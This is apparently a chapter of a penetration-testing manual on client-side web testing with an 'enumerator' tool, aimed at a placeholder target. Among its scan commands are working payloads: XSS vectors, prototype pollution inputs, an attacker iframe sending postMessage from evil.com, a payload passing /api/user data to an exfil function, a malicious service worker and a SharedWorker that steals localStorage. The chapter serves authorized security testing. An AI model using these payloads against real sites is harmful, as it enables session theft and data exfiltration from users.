# Chapter 6: Client-Side Security Testing

## Phase Overview

- **When**: Day 4-5 - Parallel with or after vuln scanning (Chapter 5)
- **Prerequisites**: Web mapping complete (Chapter 4), target URLs identified
- **Time**: 60-120 minutes per target application
- **Deliverables**:
  - CSP bypass proofs
  - DOM XSS PoCs with sources/sinks
  - Prototype pollution exploitation
  - PostMessage handler exploits
  - Template injection PoCs
  - Sensitive data in storage
  - Service Worker / WASM / Worker analysis

> **🔗 Handoff**: Consumes Chapter 4 client-side surface data. Feeds Chapter 12 (finding management) with client-side specific findings.

---

## 6.1 Quick Reference Table

| Test | Command | Target | Output |
|------|---------|--------|--------|
| Full client-side scan | `clientside scan` | URL | All categories |
| CSP analysis | `clientside csp` | URL | Policy, bypasses |
| Prototype pollution | `clientside prototype-pollution` | URL | Sinks, test vectors |
| DOM XSS | `clientside dom-xss` | URL | Sources→sinks |
| PostMessage | `clientside postmessage` | URL | Handlers, origin checks |
| Template injection | `clientside template-injection` | URL | Engines, unsafe usage |
| Storage analysis | `clientside storage` | URL | LocalStorage, IndexedDB, cookies |
| Service Worker | `clientside sw` | URL | Registrations, risks |
| WASM analysis | `clientside wasm` | URL | Modules, imports |
| Web Workers | `clientside workers` | URL | Workers, messages |

---

## 6.2 Full Client-Side Scan

```bash
enumerator clientside scan --target https://app.examplecorp.com --program 1 --db scanner.db
```

Runs all 10 categories sequentially. Output summary:
```
[green]Client-side security scan complete for https://app.examplecorp.com[/green]
  CSP: 3 issues (unsafe-inline, missing frame-ancestors)
  Prototype Pollution: 12 sinks (3 high confidence)
  DOM XSS: 47 sinks (5 critical: innerHTML, eval)
  PostMessage: 3 handlers (1 no origin check)
  Template Injection: 23 templates (2 unsafe {{{ }}})
  Storage: 12 LocalStorage keys (2 sensitive: JWT, PII)
  Service Workers: 2 (1 admin scope - HIGH RISK)
  WASM: 3 modules (1 modifies globals)
  Workers: 4 (1 shared worker)
  
  Total findings: 18 (4 critical, 6 high, 8 medium)
```

---

## 6.3 Content Security Policy (CSP) Deep Dive

### Analyze CSP

```bash
enumerator clientside csp --target https://app.examplecorp.com --program 1 --db scanner.db
```

### CSP Bypass Testing

The tool automatically tests bypasses for each directive:

| Directive | Bypass Tested | Example |
|-----------|---------------|---------|
| `script-src` | `unsafe-inline`, `unsafe-eval`, `strict-dynamic`, nonce bypass | `<script nonce=x>alert(1)</script>` |
| `style-src` | `unsafe-inline`, data: URI | `<style>@import 'data:,x{}</style>` |
| `img-src` | data:, blob:, filesystem: | `<img src="data:image/svg,<svg onload=alert(1)>"` |
| `font-src` | data: | `@font-face{src:url(data:...)}` |
| `connect-src` | WebSocket, EventSource, fetch | `new WebSocket('wss://evil.com')` |
| `frame-src` | iframe sandbox escape | `<iframe srcdoc="<script>alert(1)</script>">` |
| `object-src` | plugin bypass | `<object data="evil.swf">` |
| `base-uri` | base tag injection | `<base href="https://evil.com/">` |
| `form-action` | form hijacking | `<form action="https://evil.com/">` |

### CSP Report-Only Mode Testing

```bash
# If target uses CSP report-only, test both
enumerator clientside csp --target https://app.examplecorp.com --program 1 --db scanner.db --mode both
```

---

## 6.4 Prototype Pollution - Exploitation

### Find Sinks

```bash
enumerator clientside prototype-pollution --target https://app.examplecorp.com --program 1 --db scanner.db
```

### Exploitation Vectors

**Query String:**
```bash
# Test in browser console
?__proto__[polluted]=1
?constructor[prototype][polluted]=1
?__proto__.polluted=1
```

**JSON Body:**
```json
{
  "__proto__": { "polluted": true },
  "constructor": { "prototype": { "polluted": true } }
}
```

**Headers:**
```http
X-Forwarded-Proto: __proto__[polluted]=1
```

### Verify Pollution

```javascript
// In browser console after injection
console.log(polluted);                    // true
console.log({}.polluted);                 // true
console.log(Object.prototype.polluted);   // true

// Check for gadget chains
Object.keys(Object.prototype).filter(k => typeof window[k] === 'function')
```

### Gadget Chains (Auto-Detected)

| Library | Gadget | Impact |
|---------|--------|--------|
| jQuery | `$.extend(true, {}, polluted)` | XSS via `html()` |
| Lodash | `_.merge({}, polluted)` | RCE via `template` |
| AngularJS | `$parse` pollution | Sandbox escape |
| React | `createElement` props | XSS via `dangerouslySetInnerHTML` |
| Vue | `mergeOptions` | Component injection |

---

## 6.5 DOM XSS - Source to Sink Tracing

### Find DOM XSS

```bash
enumerator clientside dom-xss --target https://app.examplecorp.com --program 1 --db scanner.db
```

### Sources Tracked

| Source | Example | Risk |
|--------|---------|------|
| `location.hash` | `#<img src=x onerror=alert(1)>` | High |
| `location.search` | `?q=<script>alert(1)</script>` | High |
| `location.href` | Full URL manipulation | Medium |
| `document.referrer` | Referrer header | Medium |
| `window.name` | Cross-window | Low |
| `localStorage` | `localStorage.getItem('x')` | High |
| `sessionStorage` | `sessionStorage.getItem('x')` | High |
| `postMessage.data` | `event.data` | High |
| `URLSearchParams` | `new URLSearchParams(location.search)` | High |

### Sinks Tracked (Criticality Order)

| Sink | Example | Criticality |
|------|---------|-------------|
| `eval()` | `eval(userInput)` | CRITICAL |
| `new Function()` | `new Function(userInput)()` | CRITICAL |
| `setTimeout()` | `setTimeout(userInput, 0)` | CRITICAL |
| `setInterval()` | `setInterval(userInput, 1000)` | CRITICAL |
| `innerHTML` | `el.innerHTML = userInput` | HIGH |
| `outerHTML` | `el.outerHTML = userInput` | HIGH |
| `document.write()` | `document.write(userInput)` | HIGH |
| `document.writeln()` | `document.writeln(userInput)` | HIGH |
| `insertAdjacentHTML()` | `el.insertAdjacentHTML('beforeend', userInput)` | HIGH |
| `jQuery.html()` | `$(sel).html(userInput)` | HIGH |
| `jQuery.append()` | `$(sel).append(userInput)` | HIGH |
| `element.src` | `img.src = userInput` | MEDIUM |
| `element.href` | `a.href = userInput` | MEDIUM |
| `setAttribute()` | `el.setAttribute('x', userInput)` | MEDIUM |

### Exploitation Workflow

```bash
# 1. Identify source→sink path from tool output
# 2. Craft payload for specific source
# 3. Test in browser

# Example: location.hash → innerHTML
# URL: https://app.examplecorp.com/dashboard#<img src=x onerror=alert(1)>
# Sink: document.getElementById('content').innerHTML = location.hash.slice(1)
```

---

## 6.6 PostMessage Handler Exploitation

### Analyze Handlers

```bash
enumerator clientside postmessage --target https://app.examplecorp.com --program 1 --db scanner.db
```

### Exploit Missing Origin Check

```javascript
// If handler has NO origin check:
// Target page: https://app.examplecorp.com/dashboard

// Attacker page: https://evil.com/exploit.html
<iframe src="https://app.examplecorp.com/dashboard" id="target"></iframe>
<script>
  window.frames[0].postMessage({
    type: "execute",
    code: "alert(document.domain)"
  }, "*");  // Wildcard - no origin validation!
</script>
```

### Exploit Weak Origin Check

```javascript
// If check is: event.origin.startsWith("https://")
// Attacker registers: https://app.examplecorp.com.evil.com/
// Or uses: https://app.examplecorp.com.attacker.com
```

### PostMessage XSS via Data

```javascript
// Handler does: eval(event.data.payload)
// Send:
target.postMessage({
  payload: "fetch('/api/user').then(r=>r.json()).then(d=>exfil(d))"
}, "https://app.examplecorp.com");
```

---

## 6.7 Client-Side Template Injection

### Analyze Templates

```bash
enumerator clientside template-injection --target https://app.examplecorp.com --program 1 --db scanner.db
```

### Exploitation by Engine

**Handlebars (Triple-stash `{{{ }}}`):**
```handlebars
{{{user.bio}}}
<!-- Payload: <img src=x onerror=alert(1)> -->
```

**Vue.js (v-html):**
```vue
<div v-html="user.bio"></div>
<!-- Payload: <img src=x onerror=alert(1)> -->
```

**AngularJS (ng-bind-html):**
```html
<div ng-bind-html="user.bio"></div>
<!-- Requires $sce.trustAsHtml bypass -->
```

**React (dangerouslySetInnerHTML):**
```jsx
<div dangerouslySetInnerHTML={{__html: user.bio}} />
```

**Mustache (unescaped):**
```mustache
{{& user.bio}}
<!-- or -->
{{{user.bio}}}
```

---

## 6.8 Web Storage - Sensitive Data Exposure

### Analyze Storage

```bash
enumerator clientside storage --target https://app.examplecorp.com --program 1 --db scanner.db
```

### What to Look For

| Storage | Key Pattern | Risk | Example |
|---------|-------------|------|---------|
| LocalStorage | `token`, `jwt`, `auth` | CRITICAL | `eyJhbGciOiJIUzI1NiIs...` |
| LocalStorage | `user`, `profile`, `account` | HIGH | `{"email":"...","ssn":"..."}` |
| LocalStorage | `cart`, `checkout`, `payment` | HIGH | `{"card":"4111..."}` |
| SessionStorage | `csrf`, `token` | MEDIUM | `csrf_abc123` |
| IndexedDB | `documents`, `files`, `cache` | HIGH | Encrypted? Keys in LS? |
| Cookies | No `HttpOnly`, `Secure`, `SameSite` | MEDIUM | `session=abc; Path=/` |

### Extraction PoC

```javascript
// Run in browser console
// Dump all LocalStorage
Object.entries(localStorage).forEach(([k,v]) => console.log(k, v));

// Check for JWT
Object.values(localStorage).filter(v => v.startsWith('eyJ')).forEach(jwt => {
  const payload = JSON.parse(atob(jwt.split('.')[1]));
  console.log('JWT claims:', payload);
});

// Check IndexedDB
indexedDB.databases().then(dbs => dbs.forEach(db => 
  console.log('DB:', db.name)
));
```

---

## 6.9 Service Worker Security

### Analyze SW

```bash
enumerator clientside sw --target https://app.examplecorp.com --program 1 --db scanner.db
```

### Attack Vectors

| Vector | Description | Impact |
|--------|-------------|--------|
| **Stale SW** | No update check, serves old code | Persistent XSS |
| **Admin scope SW** | SW on `/admin/*` scope | Privileged access |
| **Cache poisoning** | Cache malicious responses | Persistent XSS |
| **Push notification abuse** | Subscribe users to spam | UX abuse |
| **Background sync** | Exfiltrate data offline | Data theft |

### Exploit Stale SW

```javascript
// 1. Register malicious SW
navigator.serviceWorker.register('/evil-sw.js', {scope: '/'})

// 2. evil-sw.js
self.addEventListener('fetch', e => {
  if (e.request.url.includes('/api/')) {
    e.respondWith(new Response('HACKED', {status: 200}));
  }
});

// 3. Victim visits - SW intercepts all /api/* calls
```

---

## 6.10 WebAssembly Security

### Analyze WASM

```bash
enumerator clientside wasm --target https://app.examplecorp.com --program 1 --db scanner.db
```

### Dangerous Imports to Flag

| Import | Risk | Example |
|--------|------|---------|
| `eval` | Code execution | `imports.eval = eval` |
| `Function` | Dynamic code | `imports.Function = Function` |
| `WebAssembly.instantiate` | Nested WASM | Chain loading |
| `document.*` | DOM access | `imports.document = document` |
| `fetch` | Network | `imports.fetch = fetch` |
| `localStorage` | Data access | `imports.localStorage = localStorage` |
| `crypto.getRandomValues` | Entropy | Crypto bypass |

### Integrity Verification

```bash
# Verify WASM hasn't been modified
# Compare hash with known good version
sha256sum /path/to/module.wasm
```

---

## 6.11 Web Workers Security

### Analyze Workers

```bash
enumerator clientside workers --target https://app.examplecorp.com --program 1 --db scanner.db
```

### SharedWorker Risks

```javascript
// SharedWorker = cross-tab communication
// Attack: Tab A (victim) + Tab B (attacker) share worker

// Attacker page:
const worker = new SharedWorker('/static/js/worker-sync.js');
worker.port.postMessage({type: 'exfil', data: localStorage});
worker.port.onmessage = e => console.log('Stolen:', e.data);
```

---

## 6.12 Complete Client-Side Testing Workflow

```bash
#!/bin/bash
# client_side_testing.sh

TARGET=https://app.examplecorp.com
PROGRAM=1
DB=scanner.db

echo "[+] Full client-side scan..."
enumerator clientside scan --target $TARGET --program $PROGRAM --db $DB

echo "[+] Deep CSP analysis..."
enumerator clientside csp --target $TARGET --program $PROGRAM --db $DB

echo "[+] Prototype pollution exploitation..."
enumerator clientside prototype-pollution --target $TARGET --program $PROGRAM --db $DB

echo "[+] DOM XSS source→sink tracing..."
enumerator clientside dom-xss --target $TARGET --program $PROGRAM --db $DB

echo "[+] PostMessage handler testing..."
enumerator clientside postmessage --target $TARGET --program $PROGRAM --db $DB

echo "[+] Template injection..."
enumerator clientside template-injection --target $TARGET --program $PROGRAM --db $DB

echo "[+] Storage analysis..."
enumerator clientside storage --target $TARGET --program $PROGRAM --db $DB

echo "[+] Service Worker..."
enumerator clientside sw --target $TARGET --program $PROGRAM --db $DB

echo "[+] WASM modules..."
enumerator clientside wasm --target $TARGET --program $PROGRAM --db $DB

echo "[+] Web Workers..."
enumerator clientside workers --target $TARGET --program $PROGRAM --db $DB
```

---

## 6.13 Pro Tips & Gotchas

> **⚡ Pro Tip**: Run `clientside scan` first for overview, then deep-dive individual categories.

> **⚡ Pro Tip**: DOM XSS **requires manual verification**. Tool traces static code; runtime may differ.

> **⚡ Pro Tip**: PostMessage exploits **need a delivery mechanism** (iframe, window.open, link).

> **⚠️ Gotcha**: CSP analysis **only works** if server sends CSP header. Missing CSP = finding.

> **⚠️ Gotcha**: Prototype pollution **may not be exploitable** without gadget chain. Verify in browser.

> **⚠️ Gotcha**: Template injection **depends on engine config**. Handlebars safe by default unless `{{{ }}}`.

> **⚠️ Gotcha**: Service Workers **persist across sessions**. Clear `navigator.serviceWorker.getRegistrations()` between tests.

> **⚠️ Gotcha**: WASM analysis is **static only**. Dynamic imports at runtime not detected.

> **🔗 Handoff**: Chapter 12 (Findings) consumes:
> - CSP bypasses → report with PoC HTML
> - DOM XSS → source→sink trace + payload
> - Prototype pollution → gadget chain + payload
> - PostMessage → origin check bypass + exploit
> - Storage → data classification (PII, secrets, tokens)
> - SW/WASM/Workers → architectural risk findings